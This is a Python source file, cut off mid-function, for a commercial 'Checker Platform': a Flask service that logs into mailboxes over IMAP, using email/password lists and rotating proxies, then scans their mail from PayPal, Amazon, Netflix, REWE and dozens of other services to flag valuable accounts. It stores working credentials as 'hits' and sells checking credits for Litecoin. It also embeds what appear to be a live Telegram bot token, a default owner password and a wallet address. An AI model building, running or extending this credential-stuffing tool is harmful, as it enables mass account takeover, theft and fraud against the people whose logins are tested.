#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Checker Platform — v19.0 (FULL)
Modes: payback | lieferando | rewe | zalando | zalando_lounge | wolt |
       amazon | otto | paypal | netflix | douglas | psn | emmy | uber |
       picnic | flaschenpost | thalia | lotto24 | temu | airbnb | eventim |
       tiktok_shop | shein | mcdonalds | aliexpress | snapchat | fashionette |
       garena | pubg | lime | check24 | sixt | miles | freenow | takeaway |
       deliveroo | cooltra | booking | bahnbonus | hm | lidl
"""
import imaplib, email, re, os, io, sys, time, json, secrets, sqlite3, threading, subprocess, urllib.request, urllib.error, random, hashlib
from functools import wraps
from datetime import datetime, timedelta
from email.header import decode_header
from email.utils import parseaddr
from concurrent.futures import ThreadPoolExecutor, as_completed
from contextlib import contextmanager
from flask import Flask, render_template_string, request, jsonify, session, redirect, url_for, send_file, abort
from templates import LOGIN_HTML, DASHBOARD_HTML

import warnings
warnings.filterwarnings("ignore", category=DeprecationWarning)
warnings.filterwarnings("ignore", message=".*utcnow.*")



try:
    from pypdf import PdfReader
    PDF_OK = True
except ImportError:
    try:
        from PyPDF2 import PdfReader
        PDF_OK = True
    except ImportError:
        PDF_OK = False

_BASE_DIR = os.path.dirname(os.path.abspath(__file__))
_DATA_DIR = os.path.join(_BASE_DIR, "data")
try:
    os.makedirs(_DATA_DIR, exist_ok=True)
    os.makedirs(os.path.join(_DATA_DIR, "backups"), exist_ok=True)
except Exception:
    pass

def _load_or_create_secret_key():
    env_key = os.environ.get("SECRET_KEY", "").strip()
    if env_key:
        return env_key
    _secret_file = os.path.join(_DATA_DIR, "secret.key")
    try:
        if os.path.exists(_secret_file):
            with open(_secret_file, "r", encoding="utf-8") as f:
                k = f.read().strip()
                if k:
                    return k
        k = secrets.token_hex(32)
        with open(_secret_file, "w", encoding="utf-8") as f:
            f.write(k)
        return k
    except Exception:
        return secrets.token_hex(32)

SECRET_KEY = _load_or_create_secret_key()
OWNER_TG_ID = int(os.environ.get("OWNER_TG_ID", "7779154169"))
THREADS = 150
JOB_DB_PUSH_EVERY = 100
WEB_PORT = int(os.environ.get("PORT", 8080))
DB_PATH = os.environ.get("DB_PATH") or os.path.join(_DATA_DIR, "checker_platform.db")
CREDITS_PER_1000 = 100
MAX_ACCOUNTS_PER_JOB = 5_000_000
MAX_FILE_SIZE_BYTES = 500 * 1024 * 1024

MODE_PAYBACK, MODE_LIEFERANDO, MODE_REWE = "payback", "lieferando", "rewe"
MODE_ZALANDO, MODE_ZALANDO_LOUNGE, MODE_WOLT = "zalando", "zalando_lounge", "wolt"
MODE_AMAZON, MODE_OTTO, MODE_PAYPAL = "amazon", "otto", "paypal"
MODE_NETFLIX, MODE_DOUGLAS, MODE_PSN = "netflix", "douglas", "psn"
MODE_EMMY, MODE_UBER = "emmy", "uber"
MODE_PICNIC, MODE_FLASCHENPOST, MODE_THALIA = "picnic", "flaschenpost", "thalia"
MODE_LOTTO24, MODE_TEMU, MODE_AIRBNB = "lotto24", "temu", "airbnb"
MODE_EVENTIM, MODE_TIKTOK_SHOP, MODE_SHEIN = "eventim", "tiktok_shop", "shein"
MODE_MCDONALDS, MODE_ALIEXPRESS, MODE_SNAPCHAT = "mcdonalds", "aliexpress", "snapchat"
MODE_FASHIONETTE, MODE_GARENA, MODE_PUBG = "fashionette", "garena", "pubg"
MODE_LIME, MODE_CHECK24, MODE_SIXT = "lime", "check24", "sixt"
MODE_MILES, MODE_FREENOW, MODE_TAKEAWAY = "miles", "freenow", "takeaway"
MODE_DELIVEROO, MODE_COOLTRA, MODE_BOOKING = "deliveroo", "cooltra", "booking"
MODE_BAHNBONUS, MODE_HM, MODE_LIDL = "bahnbonus", "hm", "lidl"
MODE_PEEK_CLOPPENBURG = "peek_cloppenburg"


MODE_BREUNINGER = "breuninger"
MODE_MEDIAMARKT = "mediamarkt"
MODE_SATURN = "saturn"
MODE_DISNEYPLUS = "disneyplus"
MODE_SPOTIFY = "spotify"
MODE_HELLOFRESH = "hellofresh"
MODE_ABOUTYOU = "aboutyou"
MODE_BURGERKING = "burgerking"

ALL_MODES = (
    MODE_PAYBACK, MODE_LIEFERANDO, MODE_REWE, MODE_ZALANDO,
    MODE_ZALANDO_LOUNGE, MODE_WOLT, MODE_AMAZON, MODE_OTTO, MODE_PAYPAL,
    MODE_NETFLIX, MODE_DOUGLAS, MODE_PSN, MODE_EMMY, MODE_UBER,
    MODE_PICNIC, MODE_FLASCHENPOST, MODE_THALIA, MODE_LOTTO24, MODE_TEMU,
    MODE_AIRBNB, MODE_EVENTIM, MODE_TIKTOK_SHOP, MODE_SHEIN, MODE_MCDONALDS,
    MODE_ALIEXPRESS, MODE_SNAPCHAT, MODE_FASHIONETTE, MODE_GARENA, MODE_PUBG,
    MODE_LIME, MODE_CHECK24, MODE_SIXT, MODE_MILES, MODE_FREENOW,
    MODE_TAKEAWAY, MODE_DELIVEROO, MODE_COOLTRA, MODE_BOOKING,
    MODE_BAHNBONUS, MODE_HM, MODE_LIDL, MODE_PEEK_CLOPPENBURG, MODE_BREUNINGER, MODE_MEDIAMARKT, MODE_SATURN,
    MODE_DISNEYPLUS, MODE_SPOTIFY, MODE_HELLOFRESH, MODE_ABOUTYOU, MODE_BURGERKING,
)

# ===== Targets =====
REWE_TARGET = "ebon@mailing.rewe.de"
ZALANDO_TARGET = "noreply@zalando.de"
ZALANDO_LOUNGE_TARGETS = ("zalando-lounge.de", "lounge.zalando.de", "newsletter.zalando-lounge.de", "noreply@zalando-lounge.de")
WOLT_TARGETS = ("noreply@wolt.com", "no-reply@wolt.com", "info@wolt.com", "wolt.com")
AMAZON_TARGETS = ("amazon.de", "amazon.com", "marketplace.amazon.de", "amazon.co.uk", "no-reply@amazon.de")
OTTO_TARGETS = ("otto.de", "aboutyou.de", "bonprix.de", "otto-group.com", "info@service.otto.de")
PAYPAL_TARGETS = ("paypal.de", "paypal.com", "service@paypal.de", "service@paypal.com")
NETFLIX_TARGETS = ("netflix.com", "noreply@netflix.com", "info@netflix.com")
DOUGLAS_TARGETS = ("douglas.de", "douglas.at", "douglas.ch", "newsletter@douglas.de")
PSN_TARGETS = ("playstation.com", "sony.com", "email.sony.com", "account.sony.com")
EMMY_TARGETS = ("emmy-sharing.de", "emmy.de", "info@emmy-sharing.de", "noreply@emmy-sharing.de", "kontakt@emmy-sharing.de")
UBER_TARGETS = ("uber.com", "uber.de", "noreply@uber.com", "support@uber.com", "receipts@uber.com", "noreply@uber.de", "uber@uber.com")

PICNIC_TARGETS = ("picnic.de", "info@email.picnic.de", "info@service.picnic.de")
FLASCHENPOST_TARGETS = ("flaschenpost.de", "auftrag@flaschenpost.de")
THALIA_TARGETS = ("thalia.de", "info@thalia.de")
LOTTO24_TARGETS = ("lotto24.de", "service@lotto24.de")
TEMU_TARGETS = ("temu.com", "temu@orders.temu.com", "orders.temu.com")
AIRBNB_TARGETS = ("airbnb.com", "airbnb.de", "automated@airbnb.com")
EVENTIM_TARGETS = ("eventim.de", "bestellstatus@eventim.de")
TIKTOK_SHOP_TARGETS = ("shop.tiktok.com", "no-reply@shop.tiktok.com", "tiktok.com")
SHEIN_TARGETS = ("sheinemail.com", "noreply@sheinemail.com", "shein.com")
MCDONALDS_TARGETS = ("mcdonalds.com", "de.mcdonalds.com", "noreply@de.mcdonalds.com")
ALIEXPRESS_TARGETS = ("aliexpress.com", "notice.aliexpress.com", "transaction@notice.aliexpress.com")
SNAPCHAT_TARGETS = ("snapchat.com", "login.snapchat.com", "login@login.snapchat.com")
FASHIONETTE_TARGETS = ("fashionette.com", "fashionette.de", "service@info.fashionette.com")
GARENA_TARGETS = ("garena.com", "account@garena.com")
PUBG_TARGETS = ("pubgmobile.com", "service@pubgmobile.com", "noreply@pubgmobile.com")
LIME_TARGETS = ("li.me", "no-reply@li.me")
CHECK24_TARGETS = ("check24.de", "kundenkonto@check24.de")
SIXT_TARGETS = ("sixt.de", "sixt.com", "service@sixt.de", "schaden@sixt.de", "no-reply@sixt.com", "noreply@sixt.com")
MILES_TARGETS = ("miles-mobility.com", "hello@miles-mobility.com", "invoice@update.miles-mobility.com")
FREENOW_TARGETS = ("free-now.com", "my.free-now.com", "no-reply@my.free-now.com")
TAKEAWAY_TARGETS = ("takeaway.com", "noreply@takeaway.com")
DELIVEROO_TARGETS = ("deliveroo.fr", "deliveroo.de", "noreply@deliveroo.fr", "orders@deliveroo.fr")
COOLTRA_TARGETS = ("cooltra.com", "noreply@cooltra.com", "no-reply@cooltra.com", "support@cooltra.com", "info@cooltra.com")
BOOKING_TARGETS = ("booking.com", "noreply@booking.com", "noreply-iam@booking.com")
BAHNBONUS_TARGETS = ("bahnbonus-praemienwelt.de", "noreply@bahnbonus-praemienwelt.de", "bahn.de", "info@mail.bahncard.bahn.de")
HM_TARGETS = ("hm.com", "delivery.hm.com", "de@delivery.hm.com")
LIDL_TARGETS = ("lidl-shop.de", "info@lidl-shop.de", "lidl.de")
PEEK_CLOPPENBURG_TARGETS = ("peek-cloppenburg.de", "peek-cloppenburg.at", "peek-cloppenburg.ch", "newsletter@peek-cloppenburg.de", "info@peek-cloppenburg.de", "noreply@peek-cloppenburg.de", "noreply@newsletter.peek-cloppenburg.de")

ONLINE_WINDOW_SEC = 300
LTC_ADDRESS = os.environ.get("LTC_ADDRESS", "Lgr6L1MzsuR2gVauuWES34ETsaTeixuPN2")
LTC_EUR_RATE = float(os.environ.get("LTC_EUR_RATE", "85.0"))
LTC_RATE_LIVE = {"value": LTC_EUR_RATE, "ts": 0.0, "source": "none", "connected": False}
LTC_RATE_REFRESH_SEC = 60
LTC_API = "https://api.blockchair.com/litecoin/dashboards/address/"
LTC_TX_API = "https://api.blockchair.com/litecoin/dashboards/transaction/"
SHOP_ORDER_TTL_MIN = 30
LATE_PAYMENT_LOOKBACK_HOURS = 6
SHOP_PACKAGES = [
    {"id": "p1m",  "credits": 1_000_000,  "eur": 5.00,   "label": "Starter"},
    {"id": "p5m",  "credits": 5_000_000,  "eur": 20.00,  "label": "Basic"},
    {"id": "p10m", "credits": 10_000_000, "eur": 35.00,  "label": "Pro"},
    {"id": "p20m", "credits": 20_000_000, "eur": 60.00,  "label": "Bulk"},
    {"id": "p50m", "credits": 50_000_000, "eur": 130.00, "label": "Mega"},
]
LOGIN_CODE_TTL_SEC = 300
LOGIN_CODE_COOLDOWN_SEC = 60
LOGIN_CODE_LEN = 6
OWNER_PASSWORD_HASH_KEY = "owner_password_hash"
OWNER_PASSWORD_SALT_KEY = "owner_password_salt"
LOGIN_BOT_TOKEN_DEFAULT = "8967355064:AAHTF6_baRHk1HgdmTR2qsvB4UUQad2RO1c"
LOGIN_BOT_USERNAME_DEFAULT = "LoginBotSite_bot"
BACKUP_INTERVAL_SEC = int(os.environ.get("BACKUP_INTERVAL_SEC", 6 * 3600))
BACKUP_DIR = os.environ.get("BACKUP_DIR", os.path.join(_DATA_DIR, "backups"))
BACKUP_KEEP = 20
SUB_RENEW_CHECK_INTERVAL = 3600

FIXED_SERVERS = {
    "web.de": "imap.web.de", "gmx.de": "imap.gmx.net", "gmx.net": "imap.gmx.net",
    "gmx.com": "imap.gmx.com", "t-online.de": "secureimap.t-online.de",
    "freenet.de": "mx.freenet.de", "mail.com": "imap.mail.com",
    "gmail.com": "imap.gmail.com", "googlemail.com": "imap.gmail.com",
    "yahoo.com": "imap.mail.yahoo.com", "yahoo.de": "imap.mail.yahoo.com",
    "aol.com": "imap.aol.com", "yandex.com": "imap.yandex.com",
    "yandex.ru": "imap.yandex.com", "mail.ru": "imap.mail.ru",
    "1und1.de": "imap.1und1.de", "ionos.de": "imap.ionos.de",
    "hotmail.com": "outlook.office365.com",
    "hotmail.de": "outlook.office365.com",
    "hotmail.co.uk": "outlook.office365.com",
    "hotmail.fr": "outlook.office365.com",
    "hotmail.it": "outlook.office365.com",
    "hotmail.es": "outlook.office365.com",
    "hotmail.nl": "outlook.office365.com",
    "hotmail.be": "outlook.office365.com",
    "hotmail.at": "outlook.office365.com",
    "hotmail.ch": "outlook.office365.com",
    "outlook.com": "outlook.office365.com",
    "outlook.de": "outlook.office365.com",
    "outlook.fr": "outlook.office365.com",
    "outlook.es": "outlook.office365.com",
    "outlook.it": "outlook.office365.com",
    "outlook.at": "outlook.office365.com",
    "outlook.be": "outlook.office365.com",
    "outlook.ch": "outlook.office365.com",
    "outlook.co.uk": "outlook.office365.com",
    "live.com": "outlook.office365.com",
    "live.de": "outlook.office365.com",
    "live.fr": "outlook.office365.com",
    "live.it": "outlook.office365.com",
    "live.es": "outlook.office365.com",
    "live.nl": "outlook.office365.com",
    "live.co.uk": "outlook.office365.com",
    "live.be": "outlook.office365.com",
    "live.at": "outlook.office365.com",
    "live.ch": "outlook.office365.com",
    "live.se": "outlook.office365.com",
    "live.dk": "outlook.office365.com",
    "live.no": "outlook.office365.com",
    "msn.com": "outlook.office365.com",
    "windowslive.com": "outlook.office365.com",
}

MICROSOFT_DOMAINS = frozenset({
    "hotmail.com", "hotmail.de", "hotmail.co.uk", "hotmail.fr", "hotmail.it",
    "hotmail.es", "hotmail.nl", "hotmail.be", "hotmail.at", "hotmail.ch",
    "outlook.com", "outlook.de", "outlook.fr", "outlook.es", "outlook.it",
    "outlook.at", "outlook.be", "outlook.ch", "outlook.co.uk",
    "live.com", "live.de", "live.fr", "live.it", "live.es", "live.nl",
    "live.co.uk", "live.be", "live.at", "live.ch", "live.se", "live.dk",
    "live.no", "msn.com", "windowslive.com",
})

def is_microsoft_mail(email_addr):
    try:
        dom = email_addr.split("@", 1)[1].lower().strip()
        return dom in MICROSOFT_DOMAINS
    except Exception:
        return False

def _hash_password(password, salt_hex):
    salt = bytes.fromhex(salt_hex)
    dk = hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"), salt, 200000)
    return dk.hex()

def set_owner_password(password):
    salt = secrets.token_hex(16)
    h = _hash_password(password, salt)
    set_setting(OWNER_PASSWORD_SALT_KEY, salt)
    set_setting(OWNER_PASSWORD_HASH_KEY, h)

def verify_owner_password(password):
    salt = get_setting(OWNER_PASSWORD_SALT_KEY, "")
    h = get_setting(OWNER_PASSWORD_HASH_KEY, "")
    if not salt or not h or not password:
        return False
    try:
        return secrets.compare_digest(_hash_password(password, salt), h)
    except Exception:
        return False

def owner_password_is_set():
    return bool(get_setting(OWNER_PASSWORD_HASH_KEY, ""))

@contextmanager
def db():
    conn = sqlite3.connect(DB_PATH, timeout=60, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA synchronous=NORMAL")
    conn.execute("PRAGMA busy_timeout=30000")
    conn.execute("PRAGMA cache_size=-20000")
    conn.execute("PRAGMA temp_store=MEMORY")
    try:
        yield conn
        conn.commit()
    except Exception:
        conn.rollback()
        raise
    finally:
        conn.close()

def init_db():
    with db() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users(
            id INTEGER PRIMARY KEY AUTOINCREMENT, tg_id INTEGER UNIQUE,
            username TEXT, display_name TEXT, role TEXT DEFAULT 'user',
            balance REAL DEFAULT 0, total_spent REAL DEFAULT 0,
            total_checks INTEGER DEFAULT 0, total_hits INTEGER DEFAULT 0,
            banned INTEGER DEFAULT 0, bot_token TEXT DEFAULT '',
            created_at TEXT, last_seen TEXT);
        CREATE TABLE IF NOT EXISTS jobs(
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, mode TEXT,
            status TEXT DEFAULT 'pending', total INTEGER DEFAULT 0, checked INTEGER DEFAULT 0,
            hits INTEGER DEFAULT 0, bad_login INTEGER DEFAULT 0, no_target INTEGER DEFAULT 0,
            connect_err INTEGER DEFAULT 0, points INTEGER DEFAULT 0, orders_total INTEGER DEFAULT 0,
            money REAL DEFAULT 0, with_2fa INTEGER DEFAULT 0, cost REAL DEFAULT 0,
            stop_flag INTEGER DEFAULT 0, created_at TEXT, finished_at TEXT);
        CREATE TABLE IF NOT EXISTS hits(
            id INTEGER PRIMARY KEY AUTOINCREMENT, job_id INTEGER, user_id INTEGER, mode TEXT,
            email TEXT, password TEXT, extra TEXT, has_2fa INTEGER DEFAULT 0,
            alive INTEGER DEFAULT -1, created_at TEXT);
        CREATE TABLE IF NOT EXISTS transactions(
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, amount REAL,
            balance_after REAL, kind TEXT, note TEXT, admin_id INTEGER, created_at TEXT);
        CREATE INDEX IF NOT EXISTS idx_u_tg ON users(tg_id);
        CREATE INDEX IF NOT EXISTS idx_j_u ON jobs(user_id);
        CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT);
        CREATE INDEX IF NOT EXISTS idx_h_j ON hits(job_id);
        CREATE INDEX IF NOT EXISTS idx_h_u ON hits(user_id);
        CREATE TABLE IF NOT EXISTS activity_log(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER, tg_id INTEGER, kind TEXT, detail TEXT,
            ip TEXT, ua TEXT, created_at TEXT);
        CREATE INDEX IF NOT EXISTS idx_log_created ON activity_log(created_at DESC);
        CREATE TABLE IF NOT EXISTS sessions_track(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER, tg_id INTEGER, sid TEXT UNIQUE,
            ip TEXT, ua TEXT, last_ping TEXT, created_at TEXT);
        CREATE INDEX IF NOT EXISTS idx_sess_last ON sessions_track(last_ping DESC);
        CREATE INDEX IF NOT EXISTS idx_sess_sid ON sessions_track(sid);
        CREATE TABLE IF NOT EXISTS shop_orders(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER, tg_id INTEGER,
            package_id TEXT, credits INTEGER, eur REAL, ltc_amount REAL,
            ltc_address TEXT, status TEXT DEFAULT 'pending',
            tx_hash TEXT, created_at TEXT, paid_at TEXT, expires_at TEXT);
        CREATE INDEX IF NOT EXISTS idx_shop_status ON shop_orders(status, created_at DESC);
        CREATE TABLE IF NOT EXISTS login_codes(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            tg_id INTEGER, code TEXT,
            created_at TEXT, expires_at TEXT, used INTEGER DEFAULT 0);
        CREATE INDEX IF NOT EXISTS idx_lc_tg ON login_codes(tg_id, created_at DESC);
        CREATE TABLE IF NOT EXISTS user_proxies(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER, proxy TEXT, enabled INTEGER DEFAULT 1,
            fail_count INTEGER DEFAULT 0, last_used TEXT, created_at TEXT);
        CREATE INDEX IF NOT EXISTS idx_uproxy ON user_proxies(user_id, enabled);
        CREATE TABLE IF NOT EXISTS subscriptions(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER, plan_id TEXT,
            status TEXT DEFAULT 'pending_payment',
            credits_per_month INTEGER,
            price_eur REAL, price_ltc REAL,
            ltc_address TEXT, tx_hash TEXT,
            started_at TEXT, expires_at TEXT,
            last_payout TEXT, total_payouts INTEGER DEFAULT 0,
            auto_renew INTEGER DEFAULT 1,
            created_at TEXT);
        CREATE INDEX IF NOT EXISTS idx_sub_user ON subscriptions(user_id, status);
        CREATE INDEX IF NOT EXISTS idx_sub_status ON subscriptions(status, expires_at);
        CREATE TABLE IF NOT EXISTS api_keys(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER NOT NULL,
            key_hash TEXT UNIQUE NOT NULL,
            key_prefix TEXT NOT NULL,
            label TEXT DEFAULT '',
            rate_limit_per_min INTEGER DEFAULT 60,
            enabled INTEGER DEFAULT 1,
            last_used TEXT,
            total_calls INTEGER DEFAULT 0,
            created_at TEXT);
        CREATE INDEX IF NOT EXISTS idx_apikey_hash ON api_keys(key_hash);
        CREATE INDEX IF NOT EXISTS idx_apikey_user ON api_keys(user_id);
        CREATE TABLE IF NOT EXISTS api_log(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            key_id INTEGER, user_id INTEGER,
            endpoint TEXT, method TEXT, ip TEXT, status INTEGER, created_at TEXT);
        CREATE INDEX IF NOT EXISTS idx_apilog_key ON api_log(key_id, created_at DESC);
        CREATE TABLE IF NOT EXISTS login_keys(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            key TEXT UNIQUE NOT NULL,
            created_by INTEGER,
            created_at TEXT,
            note TEXT DEFAULT '',
            redeemed_by_tg_id INTEGER DEFAULT NULL,
            redeemed_at TEXT DEFAULT NULL);
        CREATE INDEX IF NOT EXISTS idx_lk_key ON login_keys(key);
        CREATE TABLE IF NOT EXISTS allowed_users(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            tg_id INTEGER UNIQUE NOT NULL,
            added_by INTEGER,
            added_at TEXT,
            note TEXT DEFAULT '');
        CREATE INDEX IF NOT EXISTS idx_au_tg ON allowed_users(tg_id);
        CREATE TABLE IF NOT EXISTS subscription_plans(
            id TEXT PRIMARY KEY, label TEXT,
            credits_per_month INTEGER, price_eur REAL,
            description TEXT, priority INTEGER DEFAULT 0,
            enabled INTEGER DEFAULT 1);
        """)
        cols = [r["name"] for r in c.execute("PRAGMA table_info(users)").fetchall()]
        if "bot_token" not in cols:
            c.execute("ALTER TABLE users ADD COLUMN bot_token TEXT DEFAULT ''")
        hit_cols = [r["name"] for r in c.execute("PRAGMA table_info(hits)").fetchall()]
        if "alive" not in hit_cols:
            c.execute("ALTER TABLE hits ADD COLUMN alive INTEGER DEFAULT -1")
        for k, v in [("ping_owner_on_sale", "1"),
                     ("ping_user_on_sale", "1"),
                     ("login_bot_token", LOGIN_BOT_TOKEN_DEFAULT),
                     ("login_bot_username", LOGIN_BOT_USERNAME_DEFAULT),
                     ("shop_discounts", "{}"),
                     ("proxy_enabled", "0")]:
            r2 = c.execute("SELECT value FROM settings WHERE key=?", (k,)).fetchone()
            if not r2:
                c.execute("INSERT INTO settings(key,value) VALUES(?,?)", (k, v))
        if not c.execute("SELECT value FROM settings WHERE key=?", (OWNER_PASSWORD_HASH_KEY,)).fetchone():
            salt = secrets.token_hex(16)
            h = _hash_password("spooky.119", salt)
            c.execute("INSERT INTO settings(key,value) VALUES(?,?)", (OWNER_PASSWORD_SALT_KEY, salt))
            c.execute("INSERT INTO settings(key,value) VALUES(?,?)", (OWNER_PASSWORD_HASH_KEY, h))
        sub_count = c.execute("SELECT COUNT(*) c FROM subscription_plans").fetchone()["c"]
        if sub_count == 0:
            for pid, lbl, cr, eur, desc, prio in [
                ("sub_starter", "Starter", 1_000_000, 8.00, "1M Credits / Monat · Standard-Speed", 1),
                ("sub_pro",     "Pro",     5_000_000, 30.00, "5M Credits / Monat · Priority Queue + Telegram-Bot", 2),
                ("sub_vip",     "VIP",     15_000_000, 70.00, "15M Credits / Monat · Priority + API + Dedicated Threads", 3),
            ]:
                c.execute("""INSERT INTO subscription_plans(id,label,credits_per_month,price_eur,description,priority,enabled)
                             VALUES(?,?,?,?,?,?,1)""", (pid, lbl, cr, eur, desc, prio))
        now = datetime.utcnow().isoformat()
        for default_tg in ALLOWED_USERS_DEFAULT:
            try:
                r2 = c.execute("SELECT id FROM allowed_users WHERE tg_id=?", (default_tg,)).fetchone()
                if not r2:
                    c.execute("INSERT INTO allowed_users(tg_id, added_by, added_at, note) VALUES(?,?,?,?)",
                              (default_tg, OWNER_TG_ID, now, "initial"))
            except Exception:
                pass
        row = c.execute("SELECT id FROM users WHERE tg_id=?", (OWNER_TG_ID,)).fetchone()
        if not row:
            c.execute("INSERT INTO users(tg_id,username,display_name,role,balance,created_at,last_seen) VALUES(?,?,?,?,?,?,?)",
                      (OWNER_TG_ID, "owner", "Owner", "owner", 999999, now, now))
        else:
            c.execute("UPDATE users SET role='owner', banned=0 WHERE tg_id=?", (OWNER_TG_ID,))
        try:
            c.execute("PRAGMA optimize")
        except Exception:
            pass

def get_or_create_user(tg_id, username=None, display_name=None):
    with db() as c:
        row = c.execute("SELECT * FROM users WHERE tg_id=?", (tg_id,)).fetchone()
        now = datetime.utcnow().isoformat()
        if row:
            c.execute("UPDATE users SET last_seen=?, username=COALESCE(?,username), display_name=COALESCE(?,display_name) WHERE tg_id=?",
                      (now, username, display_name, tg_id))
            return dict(c.execute("SELECT * FROM users WHERE tg_id=?", (tg_id,)).fetchone())
        role = "owner" if int(tg_id) == OWNER_TG_ID else "user"
        bal = 999999.0 if role == "owner" else 100.0
        c.execute("INSERT INTO users(tg_id,username,display_name,role,balance,created_at,last_seen) VALUES(?,?,?,?,?,?,?)",
                  (tg_id, username or "", display_name or "", role, bal, now, now))
        return dict(c.execute("SELECT * FROM users WHERE tg_id=?", (tg_id,)).fetchone())

def get_user_by_tg(tg_id):
    with db() as c:
        r = c.execute("SELECT * FROM users WHERE tg_id=?", (tg_id,)).fetchone()
        return dict(r) if r else None

def list_users(limit=200):
    with db() as c:
        return [dict(r) for r in c.execute("SELECT * FROM users ORDER BY role DESC, balance DESC LIMIT ?", (limit,)).fetchall()]

def adjust_balance(user_id, amount, kind, note="", admin_id=None):
    with db() as c:
        row = c.execute("SELECT balance FROM users WHERE id=?", (user_id,)).fetchone()
        if not row:
            return None
        new_bal = max(0.0, float(row["balance"]) + float(amount))
        c.execute("UPDATE users SET balance=? WHERE id=?", (new_bal, user_id))
        c.execute("INSERT INTO transactions(user_id,amount,balance_after,kind,note,admin_id,created_at) VALUES(?,?,?,?,?,?,?)",
                  (user_id, amount, new_bal, kind, note, admin_id, datetime.utcnow().isoformat()))
        return new_bal

def create_job(user_id, mode, total, cost):
    with db() as c:
        cur = c.execute("INSERT INTO jobs(user_id,mode,status,total,cost,created_at) VALUES(?,?,?,?,?,?)",
                        (user_id, mode, "running", total, cost, datetime.utcnow().isoformat()))
        return cur.lastrowid

def update_job(job_id, **fields):
    if not fields: return
    cols = ", ".join(f"{k}=?" for k in fields)
    with db() as c:
        c.execute(f"UPDATE jobs SET {cols} WHERE id=?", list(fields.values()) + [job_id])

def get_job(job_id):
    with db() as c:
        r = c.execute("SELECT * FROM jobs WHERE id=?", (job_id,)).fetchone()
        return dict(r) if r else None

def get_user_jobs(user_id, limit=15):
    with db() as c:
        return [dict(r) for r in c.execute("SELECT * FROM jobs WHERE user_id=? ORDER BY id DESC LIMIT ?", (user_id, limit)).fetchall()]

def add_hit(job_id, user_id, mode, email_addr, password, extra, has_2fa):
    with db() as c:
        cur = c.execute("INSERT INTO hits(job_id,user_id,mode,email,password,extra,has_2fa,created_at) VALUES(?,?,?,?,?,?,?,?)",
                  (job_id, user_id, mode, email_addr, password, json.dumps(extra, ensure_ascii=False), 1 if has_2fa else 0, datetime.utcnow().isoformat()))
        c.execute("UPDATE users SET total_hits=total_hits+1 WHERE id=?", (user_id,))
        return cur.lastrowid

def get_job_hits(job_id):
    with db() as c:
        out = []
        for r in c.execute("SELECT * FROM hits WHERE job_id=? ORDER BY id", (job_id,)).fetchall():
            d = dict(r)
            try: d["extra"] = json.loads(d["extra"] or "{}")
            except Exception: d["extra"] = {}
            out.append(d)
        return out

def get_user_hits(user_id, limit=2000):
    with db() as c:
        out = []
        for r in c.execute("SELECT * FROM hits WHERE user_id=? ORDER BY id DESC LIMIT ?", (user_id, limit)).fetchall():
            d = dict(r)
            try: d["extra"] = json.loads(d["extra"] or "{}")
            except Exception: d["extra"] = {}
            out.append(d)
        return out

def get_transactions(user_id, limit=20):
    with db() as c:
        return [dict(r) for r in c.execute("SELECT * FROM transactions WHERE user_id=? ORDER BY id DESC LIMIT ?", (user_id, limit)).fetchall()]

def get_setting(key, default=""):
    with db() as c:
        r = c.execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
        return r["value"] if r else default

def set_setting(key, value):
    with db() as c:
        c.execute("INSERT INTO settings(key,value) VALUES(?,?) ON CONFLICT(key) DO UPDATE SET value=excluded.value", (key, value))

_PROXY_LOCK = threading.Lock()
_PROXY_INDEX = {}

def get_user_proxies(user_id, only_enabled=True):
    with db() as c:
        if only_enabled:
            rows = c.execute("SELECT * FROM user_proxies WHERE user_id=? AND enabled=1 ORDER BY id", (user_id,)).fetchall()
        else:
            rows = c.execute("SELECT * FROM user_proxies WHERE user_id=? ORDER BY id", (user_id,)).fetchall()
        return [dict(r) for r in rows]

def pick_proxy_for_user(user_id):
    proxies = get_user_proxies(user_id, only_enabled=True)
    if not proxies: return None
    with _PROXY_LOCK:
        idx = _PROXY_INDEX.get(user_id, 0) % len(proxies)
        _PROXY_INDEX[user_id] = idx + 1
        return proxies[idx]

def bump_proxy_fail(proxy_id):
    try:
        with db() as c:
            c.execute("UPDATE user_proxies SET fail_count=fail_count+1 WHERE id=?", (proxy_id,))
            row = c.execute("SELECT fail_count FROM user_proxies WHERE id=?", (proxy_id,)).fetchone()
            if row and row["fail_count"] >= 5:
                c.execute("UPDATE user_proxies SET enabled=0 WHERE id=?", (proxy_id,))
    except Exception: pass

def parse_proxy_string(s):
    s = (s or "").strip()
    if not s: return None
    ptype = "socks5"
    if "://" in s:
        scheme, s = s.split("://", 1)
        scheme = scheme.lower()
        if scheme in ("http", "https"): ptype = "http"
        elif scheme.startswith("socks"): ptype = "socks5"
    if "@" in s and s.count(":") >= 3:
        auth, hostport = s.rsplit("@", 1)
        user, _, pw = auth.partition(":")
        host, _, port = hostport.partition(":")
        return {"host": host, "port": port, "user": user, "pass": pw, "type": ptype}
    parts = s.split(":")
    if len(parts) == 2: return {"host": parts[0], "port": parts[1], "user": "", "pass": "", "type": ptype}
    if len(parts) == 4: return {"host": parts[0], "port": parts[1], "user": parts[2], "pass": parts[3], "type": ptype}
    return None

def proxy_enabled_globally():
    return get_setting("proxy_enabled", "0") == "1"

def get_shop_discounts():
    raw = get_setting("shop_discounts", "{}")
    try: d = json.loads(raw) if raw else {}
    except Exception: d = {}
    out = {}
    for k, v in (d or {}).items():
        try:
            pct = max(0.0, min(100.0, float(v)))
            out[str(k)] = pct
